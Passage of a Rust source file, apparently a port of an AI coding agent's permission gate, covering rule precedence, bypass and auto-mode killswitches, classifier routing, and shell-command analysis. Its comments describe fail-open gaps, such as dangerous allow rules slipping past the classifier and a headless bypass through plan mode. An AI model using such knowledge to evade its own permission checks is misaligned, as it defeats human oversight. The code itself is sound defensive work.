//! `PermissionPolicy::authorize` — rule-driven decision + mode fallback.
//!
//! Deny and ask rules precede grants. Tool-local safety checks retain their
//! provenance, and unmatched calls continue through the active mode and the
//! live classifier/prompt gate.

use crate::auto_edit_safety::{check_path_safety_for_auto_edit, AutoEditSafety};
use crate::defaults_per_tool::tool_default;
use crate::denial_tracking::DenialTrackingState;
use crate::filesystem::{
    file_tool_kind, input_path_for_tool, path_in_allowed_working_path, permission_rule_path_forms,
    test_rule_pattern, FileToolKind, FsRoots, RulePatternMatch,
};
use crate::gate::PromptDefault;
use crate::mode::PermissionMode;
use crate::result::{
    PermissionDecisionReason, PermissionMetadata, PermissionPrompt, PermissionResult,
};
use crate::rule::{PermissionBehavior, PermissionRule, PermissionRuleSource};
use crate::shell_command;
use crate::working_dirs::AdditionalWorkingDirs;
#[cfg(test)]
use lingxi_core::types::utf16_json::JsonValueView;
use lingxi_core::types::utf16_json::Utf16JsonProjection;

tokio::task_local! {
    static SCOPED_EDITOR: (String, Utf16JsonProjection);
}

/// Recheck host authority before relaxing only the Plan mutation prompt.
/// No serialized permission layer can issue this grant.
pub async fn check_scoped_editor<F: std::future::Future>(
    agent: Option<&lingxi_core::types::AgentId>,
    name: &str,
    input: &Utf16JsonProjection,
    memory_source: Option<&Utf16JsonProjection>,
    check: F,
) -> F::Output {
    let owned = matches!(name, "Write" | "Edit")
        && input.string_at("/file_path").is_some_and(|path| {
            lingxi_core::host::teammate_plan::own_plan_file_root(agent, std::path::Path::new(path))
                .is_some()
        });
    let memory = memory_source.is_some_and(|source| {
        matches!(name, "Write" | "Edit")
            && source.string_units("/file_path").is_some()
            && source.string_units("/file_path") == input.string_units("/file_path")
            && lingxi_core::host::memory_tool_scope::memory_tool_scope_directory(name, source)
                .is_some()
    });
    if owned || memory {
        SCOPED_EDITOR
            .scope((name.to_owned(), input.clone()), check)
            .await
    } else {
        check.await
    }
}

use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::sync::Mutex;

/// Base commands a Bash invocation may auto-allow in `AcceptEdits` mode — 1:1
/// with claude-code `ACCEPT_EDITS_ALLOWED_COMMANDS` (`BashTool/modeValidation.ts:7-15`).
/// `sed` is included here but is FURTHER gated by the sed auto-allow verdict
/// (`sedValidation.ts`): it auto-allows only when [`crate::sed_validation::SedVerdict::Safe`].
const ACCEPT_EDITS_ALLOWED_COMMANDS: [&str; 7] =
    ["mkdir", "touch", "rm", "rmdir", "mv", "cp", "sed"];

/// Rule sources in citation-walk order, byte-locked to claude-code's `Szn`
/// (`[...Tw,"cliArg","command","session",…]` with `Tw=["userSettings",
/// "projectSettings","localSettings","flagSettings","policySettings"]`) — #35.
/// `first_match` walks each behavior bucket in this order and cites the FIRST
/// matching rule. This is CITATION precedence only: the deny-wins outcome is
/// behavior-first (`authorize_inner` checks the whole deny bucket before ask
/// before allow), so the source order never changes the allow/deny DECISION —
/// only which source's rule is reported. (Was the exact reverse of this.)
const SOURCES_BY_PRIORITY: [PermissionRuleSource; 10] = [
    PermissionRuleSource::Settings(lingxi_core::types::SettingsScope::User),
    PermissionRuleSource::Settings(lingxi_core::types::SettingsScope::Project),
    PermissionRuleSource::Settings(lingxi_core::types::SettingsScope::Local),
    PermissionRuleSource::FlagSettings,
    PermissionRuleSource::Settings(lingxi_core::types::SettingsScope::Managed),
    PermissionRuleSource::CliArg,
    PermissionRuleSource::Command,
    PermissionRuleSource::Session,
    // 2.1.215 `fJr` tail — lowest citation precedence, walked last.
    PermissionRuleSource::ToolsNarrowing,
    PermissionRuleSource::McpServerPolicy,
];

/// Native `xl` tool-wide Read-deny source filter. Read content denies use the
/// complete source list through `Un(..., "read", "deny")`.
fn native_read_tool_wide_deny_sources() -> Vec<PermissionRuleSource> {
    SOURCES_BY_PRIORITY
        .into_iter()
        .filter(|source| {
            !matches!(
                source,
                PermissionRuleSource::ToolsNarrowing
                    | PermissionRuleSource::CliArg
                    | PermissionRuleSource::Command
            )
        })
        .collect()
}

/// One permission walk's already-parsed Bash view. Native builds one AST view
/// before checking the whole command, then reuses it for its per-command
/// decisions. Keep the text rule candidates and source spans together so tree
/// construction never reparses the parent command with a second grammar.
#[derive(Default)]
struct ShellCommandAnalysis {
    #[cfg(feature = "bash-ast")]
    bash_ast: Option<crate::bash_ast_security::ParseForSecurityResult>,
    rule_candidates: Vec<String>,
    reason_tree: Option<ShellReasonTree>,
}

/// Native has two distinct reason-tree producers. `m6o` reduces pipeline
/// children with ordered `Map.set` (last duplicate value wins); `a6t` uses
/// last-wins maps for its early Deny/Allow returns and a rank/tie reducer for
/// its general Ask path. `TextFallback` keeps the existing feature-off text
/// splitter behavior, but is not claimed as a Native parser path.
enum ShellReasonTree {
    #[cfg_attr(not(feature = "bash-ast"), allow(dead_code))]
    Pipeline(Vec<String>),
    #[cfg_attr(not(feature = "bash-ast"), allow(dead_code))]
    Ast(Vec<String>),
    #[cfg(not(feature = "bash-ast"))]
    TextFallback(Vec<String>),
}

/// Native's fast `$4t` walk can object before the general `a6t` compound
/// fallback. A final mode prompt represents its passthrough, while global
/// checks (`cB`, dangerous removal, sandbox grants) return before a tree.
#[derive(Clone, Copy, PartialEq, Eq)]
enum ShellDecisionOrigin {
    WholeCommand,
    Preliminary,
    ModeFallback,
}

/// Current Native checks have two different callers: y9t inspects permission
/// before the Mod callback completes; z7o applies execution restrictions later.
/// These are stages of the same protocol, not version-compatibility branches.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum PermissionCheckPhase {
    ToolCheck,
    Execution,
}

fn analyze_shell_command(tool_name: &str, input: &Utf16JsonProjection) -> ShellCommandAnalysis {
    if !shell_command::is_shell_tool(tool_name) {
        return ShellCommandAnalysis::default();
    }
    let Some(command) = shell_command::command_from_input(input) else {
        return ShellCommandAnalysis::default();
    };

    #[cfg(feature = "bash-ast")]
    {
        let (bash_ast, pipeline_segments) =
            crate::bash_ast_security::parse_for_security_with_pipeline_segments(command);
        let (rule_candidates, reason_tree) = match &bash_ast {
            crate::bash_ast_security::ParseForSecurityResult::Simple { commands } => {
                let rule_candidates = commands
                    .iter()
                    .filter(|command| !command.env_vars.is_empty())
                    .map(|command| command.argv.join(" "))
                    .filter(|command| !command.is_empty())
                    .collect();
                let reason_tree = if let Some(segments) =
                    pipeline_segments.filter(|segments| segments.len() > 1)
                {
                    Some(ShellReasonTree::Pipeline(segments))
                } else {
                    let commands = commands
                        .iter()
                        .map(|command| command.text.trim().to_string())
                        .filter(|command| !command.is_empty())
                        .collect::<Vec<_>>();
                    (!commands.is_empty()).then_some(ShellReasonTree::Ast(commands))
                };
                (rule_candidates, reason_tree)
            }
            // The existing shell-rule matcher keeps its own current-version
            // text fallback. A reason tree needs parser-derived child spans;
            // do not invent them after AST parsing is unavailable.
            crate::bash_ast_security::ParseForSecurityResult::ParseUnavailable => {
                (Vec::new(), None)
            }
            crate::bash_ast_security::ParseForSecurityResult::TooComplex { .. } => {
                (Vec::new(), None)
            }
        };
        ShellCommandAnalysis {
            bash_ast: Some(bash_ast),
            rule_candidates,
            reason_tree,
        }
    }

    #[cfg(not(feature = "bash-ast"))]
    ShellCommandAnalysis {
        rule_candidates: Vec::new(),
        reason_tree: Some(ShellReasonTree::TextFallback(shell_command::split_command(
            command,
        ))),
    }
}

fn result_behavior(result: &PermissionResult) -> PermissionBehavior {
    match result {
        PermissionResult::Allow { .. } => PermissionBehavior::Allow,
        PermissionResult::Deny { .. } => PermissionBehavior::Deny,
        PermissionResult::Ask { .. } => PermissionBehavior::Ask,
    }
}

fn result_reason(result: &PermissionResult) -> &PermissionDecisionReason {
    match result {
        PermissionResult::Allow { reason, .. }
        | PermissionResult::Deny { reason, .. }
        | PermissionResult::Ask { reason, .. } => reason,
    }
}

/// The Native `Ast` Mod projection selects the first same-behavior child rule
/// in insertion order.
#[cfg(any(test, not(feature = "bash-ast")))]
fn first_rule_for_behavior(
    reason: &PermissionDecisionReason,
    behavior: PermissionBehavior,
) -> Option<&PermissionRule> {
    match reason {
        PermissionDecisionReason::MatchedRule { rule } => Some(rule),
        PermissionDecisionReason::SubcommandResults { reasons } => {
            reasons.iter().find_map(|(_, result)| {
                (result_behavior(result) == behavior)
                    .then(|| first_rule_for_behavior(result_reason(result), behavior))
                    .flatten()
            })
        }
        _ => None,
    }
}

#[cfg(test)]
fn first_subcommand_rule_for_behavior(
    reasons: &[(Utf16JsonProjection, Box<PermissionResult>)],
    behavior: PermissionBehavior,
) -> Option<&PermissionRule> {
    reasons.iter().find_map(|(_, result)| {
        (result_behavior(result) == behavior)
            .then(|| first_rule_for_behavior(result_reason(result), behavior))
            .flatten()
    })
}

fn result_reason_with_subcommands(
    result: PermissionResult,
    reasons: indexmap::IndexMap<String, Box<PermissionResult>>,
    producer: &ShellReasonTree,
    original_input: &Utf16JsonProjection,
    tool_name: &str,
) -> PermissionResult {
    // Native m6o copies the first denied pipeline child message; a6t/O4t
    // keeps the full-command message for ordinary AST compounds.
    let pipeline_denial = matches!(producer, ShellReasonTree::Pipeline(_))
        .then(|| {
            reasons.values().find_map(|result| match result.as_ref() {
                PermissionResult::Deny { explanation, .. } => Some(explanation.clone()),
                _ => None,
            })
        })
        .flatten();
    let native_compound_input = matches!(
        producer,
        ShellReasonTree::Pipeline(_) | ShellReasonTree::Ast(_)
    );
    let reason = PermissionDecisionReason::SubcommandResults {
        reasons: reasons
            .into_iter()
            .map(|(command, result)| (Utf16JsonProjection::from(command), result))
            .collect(),
    };
    match result {
        PermissionResult::Allow {
            updated_input,
            update_destination,
            metadata,
            ..
        } => PermissionResult::Allow {
            reason,
            updated_input: if native_compound_input {
                Some(original_input.clone())
            } else {
                updated_input
            },
            update_destination,
            metadata,
        },
        PermissionResult::Deny {
            explanation,
            metadata,
            ..
        } => PermissionResult::Deny {
            reason,
            explanation: if matches!(producer, ShellReasonTree::Ast(_)) {
                crate::source_input::trimmed_string_field_projection(original_input, "command")
                    .map(|command| {
                        let prefix = format!("Permission to use {tool_name} with command ");
                        crate::source_input::joined_text(&[
                            crate::source_input::TextPart::Generated(&prefix),
                            crate::source_input::TextPart::Source(&command),
                            crate::source_input::TextPart::Generated(" has been denied."),
                        ])
                    })
                    .or(explanation)
            } else {
                pipeline_denial.unwrap_or(explanation)
            },
            metadata,
        },
        PermissionResult::Ask {
            mut prompt,
            pending_classifier_check,
            mut metadata,
            ..
        } => {
            if let PermissionDecisionReason::SubcommandResults { reasons } = &reason {
                if metadata.permission_suggestions.is_some() {
                    metadata.permission_suggestions = bash_compound_suggestions(tool_name, reasons);
                }
                let parts = reasons
                    .iter()
                    .filter(|(_, child)| result_behavior(child) == PermissionBehavior::Ask)
                    .map(|(command, _)| {
                        command
                            .string_at("")
                            .map(|text| {
                                crate::source_input::generated_text(
                                    &shell_command::strip_output_redirections(text),
                                )
                            })
                            .unwrap_or_else(|| command.clone())
                    })
                    .collect::<Vec<_>>();
                prompt.message = match parts.as_slice() {
                    [] => format!("This {tool_name} command contains multiple operations that require approval").into(),
                    [part] => {
                        let prefix = format!(
                            "This {tool_name} command contains multiple operations. The following part requires approval: "
                        );
                        crate::source_input::joined_text(&[
                            crate::source_input::TextPart::Generated(&prefix),
                            crate::source_input::TextPart::Source(part),
                        ])
                    }
                    _ => {
                        let prefix = format!(
                            "This {tool_name} command contains multiple operations. The following parts require approval: "
                        );
                        let mut message_parts = vec![
                            crate::source_input::TextPart::Generated(&prefix),
                        ];
                        for (index, part) in parts.iter().enumerate() {
                            if index > 0 {
                                message_parts.push(crate::source_input::TextPart::Generated(", "));
                            }
                            message_parts.push(crate::source_input::TextPart::Source(part));
                        }
                        crate::source_input::joined_text(&message_parts)
                    }
                };
            }
            PermissionResult::Ask {
                reason,
                prompt,
                pending_classifier_check,
                metadata,
            }
        }
    }
}

fn bash_compound_suggestions(
    tool_name: &str,
    reasons: &[(Utf16JsonProjection, Box<PermissionResult>)],
) -> Option<Utf16JsonProjection> {
    let mut contents = Vec::new();
    for (_, child) in reasons {
        if let PermissionResult::Ask { metadata, .. } = child.as_ref() {
            let suggestions = metadata.permission_suggestions.as_ref()?;
            let group =
                crate::allow_suggestion::permission_persistence_rule_set(tool_name, suggestions)?;
            for rule in group.rules {
                contents.push(rule.value.rule_content_text()?.to_owned());
            }
        }
    }
    crate::allow_suggestion::bash_permission_suggestions(tool_name, contents)
}

#[cfg(feature = "bash-ast")]
fn native_inline_shell_script_may_be_checked(
    parsed: Option<&crate::bash_ast_security::ParseForSecurityResult>,
) -> bool {
    use crate::bash_ast_security::ParseForSecurityResult;

    let Some(ParseForSecurityResult::Simple { commands }) = parsed else {
        // An unavailable or too-complex AST does not prove the Native inline
        // checker has no script to inspect.
        return true;
    };
    const NATIVE_SHELLS: &[&str] = &[
        "bash", "sh", "zsh", "dash", "ksh", "mksh", "ash", "hush", "rbash",
    ];
    let normalized_name = |token: &str| {
        let basename = token
            .rsplit(|character| matches!(character, '/' | '\\'))
            .next()
            .unwrap_or(token)
            .to_ascii_lowercase();
        let Some((base, suffix)) = basename.rsplit_once('-') else {
            return basename;
        };
        let numeric_version = !suffix.is_empty()
            && suffix
                .split('.')
                .all(|part| !part.is_empty() && part.bytes().all(|byte| byte.is_ascii_digit()));
        if numeric_version {
            base.to_string()
        } else {
            basename
        }
    };
    commands.iter().any(|command| {
        let Some(executable) = command.argv.first() else {
            return false;
        };
        let executable = normalized_name(executable);
        let argument_start = if matches!(executable.as_str(), "busybox" | "toybox") {
            let Some(shell) = command.argv.get(1).map(|arg| normalized_name(arg)) else {
                return false;
            };
            if !NATIVE_SHELLS.contains(&shell.as_str()) {
                return false;
            }
            2
        } else if NATIVE_SHELLS.contains(&executable.as_str()) {
            1
        } else {
            return false;
        };
        // Native wgr() advances over arguments consumed by `-o`/`-O` and
        // known long options while searching for `-c`. Inspecting only the
        // initial flag run would miss e.g. `bash -o posix -c ...`; scan the
        // remaining argv conservatively so that option ordering cannot skip an
        // inline script which Native may send through sye()/Znn().
        command.argv[argument_start..]
            .iter()
            .any(|arg| arg.starts_with('-') && arg.contains('c'))
    })
}

fn safe_ast_child_allow_result(result: &PermissionResult) -> bool {
    match result {
        PermissionResult::Allow { reason, .. } => match reason {
            PermissionDecisionReason::MatchedRule { rule } => rule.value.rule_content.is_some(),
            PermissionDecisionReason::PermissionMode {
                mode: PermissionMode::AcceptEdits,
            } => true,
            PermissionDecisionReason::Other { reason } => {
                crate::source_input::equals_text(reason, "Read-only command is allowed")
            }
            PermissionDecisionReason::SubcommandResults { reasons } => {
                !reasons.is_empty()
                    && reasons
                        .iter()
                        .all(|(_, child)| safe_ast_child_allow_result(child))
            }
            _ => false,
        },
        _ => false,
    }
}

fn subcommand_decision_rank(result: &PermissionResult) -> u8 {
    match result_behavior(result) {
        PermissionBehavior::Deny => 3,
        PermissionBehavior::Ask => 2,
        PermissionBehavior::Allow => 0,
    }
}

fn tree_matches_parent(
    parent: PermissionBehavior,
    reasons: &indexmap::IndexMap<String, Box<PermissionResult>>,
) -> bool {
    match parent {
        PermissionBehavior::Allow => reasons
            .values()
            .all(|result| result_behavior(result) == PermissionBehavior::Allow),
        PermissionBehavior::Deny => reasons
            .values()
            .any(|result| result_behavior(result) == PermissionBehavior::Deny),
        PermissionBehavior::Ask => {
            !reasons
                .values()
                .any(|result| result_behavior(result) == PermissionBehavior::Deny)
                && reasons
                    .values()
                    .any(|result| result_behavior(result) == PermissionBehavior::Ask)
        }
    }
}

fn preserve_rootless_content_rule(result: &PermissionResult, roots_available: bool) -> bool {
    let PermissionDecisionReason::MatchedRule { rule } = result_reason(result) else {
        return false;
    };
    // With no roots the existing phase-2 contract treats content rules as
    // tool-wide. Do not manufacture a child attribution for that legacy API
    // state; this producer must not redefine it as NoMatch.
    if !roots_available && rule.value.rule_content.is_some() {
        return true;
    }
    false
}

// Native fu searches SafetyCheck, including nested child reasons. The a6t
// equal-rank reducer prefers a new safety objection; rule presence is unrelated.
fn has_subcommand_safety_reason(reason: &PermissionDecisionReason) -> bool {
    match reason {
        PermissionDecisionReason::SafetyCheck { .. } => true,
        PermissionDecisionReason::SubcommandResults { reasons } => reasons
            .iter()
            .any(|(_, result)| has_subcommand_safety_reason(result_reason(result))),
        _ => false,
    }
}

fn replace_duplicate_child(
    producer: &ShellReasonTree,
    parent_behavior: PermissionBehavior,
    existing: &PermissionResult,
    replacement: &PermissionResult,
) -> bool {
    match producer {
        // Native m6o calls Map.set in segment order. Replacing an existing key
        // changes its value to the final child result while preserving its first
        // insertion position.
        ShellReasonTree::Pipeline(_) => true,
        // Native a6t's Deny and all-Allow returns build `new Map(Ot.map(...))`,
        // so duplicate keys keep their last child. Only the general Ask branch
        // uses the behavior-rank/reason-presence reducer.
        ShellReasonTree::Ast(_) if parent_behavior != PermissionBehavior::Ask => true,
        ShellReasonTree::Ast(_) => {
            let new_rank = subcommand_decision_rank(replacement);
            let old_rank = subcommand_decision_rank(existing);
            new_rank > old_rank
                || (new_rank == old_rank
                    && has_subcommand_safety_reason(result_reason(replacement))
                    && !has_subcommand_safety_reason(result_reason(existing)))
        }
        #[cfg(not(feature = "bash-ast"))]
        ShellReasonTree::TextFallback(_) => {
            let new_rank = subcommand_decision_rank(replacement);
            let old_rank = subcommand_decision_rank(existing);
            new_rank > old_rank
                || (new_rank == old_rank
                    && first_rule_for_behavior(
                        result_reason(replacement),
                        result_behavior(replacement),
                    )
                    .is_some()
                    && first_rule_for_behavior(result_reason(existing), result_behavior(existing))
                        .is_none())
        }
    }
}
// ── 2.1.263 working-directory confinement copy (byte-locked) ────────────────

/// Oracle `ov` — the `permissions.blockReadsOutsideWorkingDirectories`
/// decision reason (`decisionReason:{type:"other", reason: ov}`); also the
/// `safetyCheck` reason the Bash-side path checks report with
/// `circuitBreaker:"outsideReadsBlocked"`.
pub const OUTSIDE_READS_BLOCKED_REASON: &str = "Reads outside the working directories are blocked (permissions.blockReadsOutsideWorkingDirectories). Add the directory with /add-dir, or remove that setting.";

/// Oracle `ic.why` — the `--restricted` half of `sc`.
pub const RESTRICTED_OUTSIDE_WHY: &str =
    "--restricted confines the file tools to the working directory.";

/// Oracle `Ctt` — `ic.reason`.
pub const RESTRICTED_OUTSIDE_REASON: &str = "--restricted: path outside the working directory";

/// Oracle `Ep.why` — the read-block half of `sc`.
pub const READ_BLOCK_WHY: &str = "the permissions.blockReadsOutsideWorkingDirectories setting blocks reads outside the working directories. Ask the user to add the directory with /add-dir, or to remove that setting.";

/// Rule-driven authorization policy.
///
/// Holds three rule buckets (allow / deny / ask) keyed by source, the active
/// mode, denial-tracking state (populated in Plan 03), and a flag that gates
/// `BypassPermissions` to defend against rogue automation.
pub struct PermissionPolicy {
    /// Active mode (drives fallback when no rule matches).
    pub mode: PermissionMode,
    /// Allow rules grouped by source.
    pub allow_rules: HashMap<PermissionRuleSource, Vec<PermissionRule>>,
    /// Deny rules grouped by source.
    pub deny_rules: HashMap<PermissionRuleSource, Vec<PermissionRule>>,
    /// Ask rules grouped by source.
    pub ask_rules: HashMap<PermissionRuleSource, Vec<PermissionRule>>,
    /// Consecutive-denial counters (Plan 03 populates this).
    pub denial_tracking: Mutex<DenialTrackingState>,
    /// Killswitch that overrides `BypassPermissions` back to `Ask`.
    pub bypass_killswitch_active: bool,
    /// Claude Code 2.1.251 restricted-session capability. This is intentionally
    /// separate from [`PermissionMode`]: it hardens tool/settings/protected-file
    /// paths without changing the user's selected permission mode.
    pub restricted: bool,
    /// Auto-mode killswitch — 1:1 with claude-code `Bpa()` (the
    /// `disableAutoMode == "disable"` settings flag at either position). When
    /// `true`, the live `set_permission_mode` gate refuses `auto`
    /// ([`crate::PolicyPermissionGate::set_permission_mode`]) with the byte-exact
    /// `Cannot set permission mode to auto: auto mode disabled by settings`
    /// message, mirroring the boot mode-load downgrade
    /// ([`crate::auto_gate::apply_auto_mode_gate`]). Set at engine boot from any
    /// disabling settings tier via [`crate::auto_mode_disabled_from_settings_json`].
    /// Defaults to `false`.
    pub auto_mode_disabled: bool,
    /// Was the session ORIGINALLY started with `BypassPermissions` available?
    /// 1:1 with TS `ToolPermissionContext.isBypassPermissionsModeAvailable`.
    /// When `true`, `Plan` mode ALSO bypasses permissions (claude-code
    /// `permissions.ts:1268-1271` `shouldBypassPermissions`) — a plan started
    /// from a bypass session keeps the bypass grant. Defaults to `false`
    /// (preserving the plan-mode mutation backstop). Production engine wiring
    /// resolves this from the launch mode/flag. Subject to the same
    /// [`Self::bypass_killswitch_active`] override as `BypassPermissions`.
    pub bypass_permissions_available: bool,
    /// Remote server-policy asks may be exempted in bypass mode. This never
    /// exempts organization ceilings or explicit deny rules.
    pub remote_mcp_server_policy_bypass_exempt: bool,
    /// Filesystem roots for per-tool file-path CONTENT matching (phase 3a).
    /// `None` preserves the phase-2 tool-wide behavior (content ignored,
    /// matched by exact tool name); production sets this via [`Self::with_roots`]
    /// so `Edit(src/**)` / `Read(./secrets/**)` match the input path.
    pub roots: Option<FsRoots>,
    /// Where a shell command starts: a `cd` of an earlier command lasts, and an agent
    /// may have a folder of its own. The gate sets it for each check; `None` is the
    /// cwd of [`Self::roots`].
    pub(crate) shell_cwd: Option<PathBuf>,
    /// Physical names already reached by non-allow rooted patterns. Native
    /// keeps these for the session, so retargeting a symlink cannot revoke a
    /// restriction on its previous landing. Live overlays share this cache.
    physical_permission_patterns: std::sync::Arc<Mutex<HashMap<(PathBuf, String), Vec<String>>>>,
    /// Allow rules stripped out on entry to [`PermissionMode::Auto`] because
    /// they would bypass the auto-mode classifier (`Bash(python:*)`, `Agent(*)`,
    /// `PowerShell(iex:*)`, …). Stashed here by
    /// [`Self::strip_dangerous_for_auto`] and re-added verbatim by
    /// [`Self::restore_dangerous`] when leaving Auto. Empty in every other mode.
    /// 1:1 with the TS `strippedDangerousRules` field on `ToolPermissionContext`.
    pub stripped_dangerous: Vec<PermissionRule>,
    /// Per-stripped-rule `(source, original_index_within_source_bucket)`, kept
    /// parallel to [`Self::stripped_dangerous`] so [`Self::restore_dangerous`]
    /// re-inserts each rule at its original position — making `strip → restore`
    /// an EXACT identity (TS only guarantees set-equality via `applyPermissionUpdate`
    /// re-add; the position record is a Rust-side strengthening, documented).
    stripped_positions: Vec<(PermissionRuleSource, usize)>,
    /// Extra directories (beyond `roots.cwd`) inside which `AcceptEdits` mode
    /// auto-allows safe file edits. 1:1 with the keys of the TS
    /// `ToolPermissionContext.additionalWorkingDirectories` map, which
    /// `allWorkingDirectories` (`filesystem.ts:667-674`) unions with the original
    /// cwd. Empty by default; production sets it via [`Self::with_working_dirs`].
    /// 1:1 with claude-code `ToolPermissionContext.additionalWorkingDirectories`
    /// — a path-keyed map carrying the SOURCE that contributed each directory
    /// (see [`crate::working_dirs`]). `rb(ctx)` is
    /// `cwd + additional_working_dirs.paths()`; `mEt(ctx)` is
    /// `cwd + additional_working_dirs.read_block_paths()`, which drops
    /// `projectSettings` entries so a checked-in settings file cannot widen
    /// `blockReadsOutsideWorkingDirectories`.
    pub additional_working_dirs: AdditionalWorkingDirs,
    /// `permissions.blockReadsOutsideWorkingDirectories` — refuse file-tool
    /// reads (Read, Grep, Glob, LSP) outside the working directories in EVERY
    /// permission mode. `true` in any settings source wins (see
    /// [`crate::loader::block_reads_outside_working_directories_from_settings_json`]).
    pub block_reads_outside_working_directories: bool,
    /// The exact Native `Options.toolAliases` source object. Keys and values
    /// remain in the UTF-16 projection so alias source enumeration never
    /// narrows JavaScript strings through Rust `String`.
    pub tool_aliases: Option<Utf16JsonProjection>,
    /// Catalog-owned connector names for deny/ask only, independent of
    /// initialize.toolAliases and of any rule source's proxy expansion.
    pub mcp_deny_aliases: std::collections::BTreeMap<String, Vec<String>>,
    /// Minimal sandbox-runtime config for the bash sandbox-auto-allow layer
    /// (`bashToolHasPermission`'s `isSandboxingEnabled() &&
    /// isAutoAllowBashIfSandboxedEnabled() && shouldUseSandbox(input)` branch).
    /// `None` (the DEFAULT) makes the sandbox-auto-allow layer a no-op, so
    /// `authorize` behaves exactly as before when absent — preserving the
    /// opt-in posture. Set via [`Self::with_sandbox_runtime`]; the `permission`
    /// crate cannot depend on the `sandbox` crate (cycle), so this carries only
    /// the three fields the auto-allow branch reads
    /// ([`crate::sandbox_auto_allow::SandboxAutoAllowConfig`]). Production folds
    /// the active settings tiers into this field at boot.
    pub sandbox_runtime: Option<crate::sandbox_auto_allow::SandboxAutoAllowConfig>,
    /// PowerShell command parser (via `pwsh`) enabling the PowerShell-specific
    /// path-containment guard. `None` (the DEFAULT) makes PowerShell path
    /// containment a passthrough no-op — exactly claude-code's behavior on a host
    /// without PowerShell — so `authorize` is byte-identical when absent. Set via
    /// [`Self::with_pwsh_parser`] at the engine boot site on hosts with `pwsh`
    /// (e.g. [`crate::powershell_parse::SystemPwshParser`]).
    pub pwsh_parser: Option<std::sync::Arc<dyn crate::powershell_parse::PwshParser>>,
    /// The session's plan files — the one write carve-out plan mode grants
    /// (2.1.266 `Zl`, consulted by `LZe`). `None` (the DEFAULT) leaves
    /// `authorize` byte-identical to the pre-carve-out behavior; the engine
    /// roots publish a shared [`crate::plan_files::PlanFileMatcher`] here and
    /// into the tool context so `ExitPlanMode` reads back the same file the
    /// model was allowed to write.
    pub plan_files: Option<std::sync::Arc<crate::plan_files::PlanFileMatcher>>,
    /// Enterprise gate that permits only managed policy rules and disables
    /// user/project/local permission persistence for the session.
    pub allow_managed_permission_rules_only: bool,
    /// `autoMode.classifyAllShell` escalation — 1:1 with claude-code `QOi()`
    /// (`fon()`), resolved TRUE when ANY settings tier sets
    /// `autoMode.classifyAllShell === true`. When set, EVERY `Bash`/`PowerShell`
    /// allow rule is treated as dangerous for the auto-mode classifier (the
    /// `R1t`/`uxt` escalation: `(e===Bash||e===PowerShell)&&fon()`), so it is
    /// suspended while auto mode is active and all shell commands route through
    /// the classifier — per the settings schema *"When true, every Bash/PowerShell
    /// allow rule is suspended while auto mode is active so all shell commands are
    /// routed through the classifier"*. Defaults to `false` (the base predicate).
    /// Set at engine boot from any enabling settings tier via
    /// [`crate::classify_all_shell_from_settings_json`].
    pub classify_all_shell: bool,
    /// PER-SPAWN `bashCommandClamp` GROUPS folded out of this call's
    /// `bash_command_clamp` permission layers
    /// ([`crate::layers::FoldedPermissionContext::bash_command_clamps`]).
    ///
    /// 1:1 with `toolPermissionContext.bashCommandClamps` (claude-code 2.1.238
    /// `gn` @287028951). While NON-EMPTY, shell execution is clamped to command
    /// forms every group admits and every non-Bash shell surface is denied — see
    /// [`crate::bash_command_clamp`]. EMPTY in every session that attaches no
    /// clamp layer (which is every session today), so `authorize` is
    /// byte-identical to its pre-clamp behavior by default.
    pub bash_command_clamps: Vec<Vec<Utf16JsonProjection>>,
    /// Apply every AUTO-mode restriction regardless of the `mode` the authorize
    /// call is actually running under: the dangerous-classifier allow-rule
    /// suspension in [`Self::rule_is_available_in_mode`], and the loop-tool
    /// carve-out that withholds `CronCreate` / `ScheduleWakeup`'s tool-local
    /// allow so they keep reaching the classifier.
    ///
    /// Set only by the gate's auto-mode `acceptEdits` SIMULATION
    /// (`PolicyPermissionGate::accept_edits_fast_path`), which is `dKo`'s
    /// "would be allowed in acceptEdits mode" probe. Upstream runs that probe
    /// with the dangerous-classifier allow rules FILTERED OUT:
    ///
    /// ```js
    /// let Lr=(Wr)=>{let Zo=yr(Wr);return!$He(Zo.toolName,Zo.ruleContent)},
    ///     yo=gs(F.alwaysAllowRules,(Wr)=>(Wr??[]).filter(Lr)), …
    ///     ko=(Wr)=>e.checkPermissions(rs,{…getAppState:()=>({…toolPermissionContext:
    ///           {...Zo.toolPermissionContext,mode:"acceptEdits",alwaysAllowRules:yo}})})
    /// ```
    ///
    /// `$He` is [`crate::dangerous_perms::is_dangerous_classifier_permission`],
    /// which this port applies through [`Self::rule_is_available_in_mode`] —
    /// but that keys on the mode being `Auto`, and the simulation deliberately
    /// passes `AcceptEdits`. Without this flag the simulation would honour
    /// `Bash(python:*)` and hand the fast path an allow the classifier was
    /// supposed to adjudicate: a FAIL-OPEN introduced by the fast path itself.
    /// Defaults to `false`, so every non-simulation authorize is untouched.
    pub apply_auto_mode_restrictions: bool,
    /// `host.launchOptions.isInteractive()` — was this process launched as an
    /// INTERACTIVE session?
    ///
    /// The only consumer is the plan-mode bypass, whose oracle predicate is
    ///
    /// ```js
    /// function zj(e,n){return e==="plan"&&n===!0&&!Ae()}
    /// function Ae(){return!n().host.launchOptions.isInteractive()}
    /// ```
    ///
    /// (2.1.270 `src_165140675.js` @64480 and `src_164505306.js` @77144). So
    /// `plan` counts as `bypassPermissions` only in a session a person is
    /// actually steering. This port had the conjunct as
    /// `!bypass_killswitch_active` instead, which is a different predicate: a
    /// HEADLESS run launched with `--dangerously-skip-permissions` and then put
    /// into plan mode got a blanket allow that upstream withholds.
    ///
    /// Defaults to `false` so a host that does not declare its launch kind
    /// fails CLOSED — the flag only ever widens permission.
    ///
    /// ⚠️ This is a LAUNCH property, not the per-call
    /// `is_non_interactive_session` / `shouldAvoidPermissionPrompts` that the
    /// gate context carries; upstream reads it from the ambient host, not from
    /// the call. It is a field rather than a process-global read so the
    /// parallel test harness cannot make one test's launch kind leak into
    /// another's authorize.
    pub interactive_session: bool,
    /// Session-scoped read-block allowances (oracle `XY` / `BK`): tool-result
    /// files, scratchpad, job `tmp/`, project temp. Empty by default so
    /// `authorize` is unchanged until the host publishes the session dirs.
    pub session_read_allowances: Vec<SessionReadAllowance>,
}

impl lingxi_core::host::permission_gate::ReadPathPolicySnapshot for PermissionPolicy {
    fn facts(&self) -> lingxi_core::host::permission_gate::ReadPathPolicyFacts {
        lingxi_core::host::permission_gate::ReadPathPolicyFacts {
            read_deny_rules_active: self.native_read_deny_rules_active(),
            restricted: self.restricted,
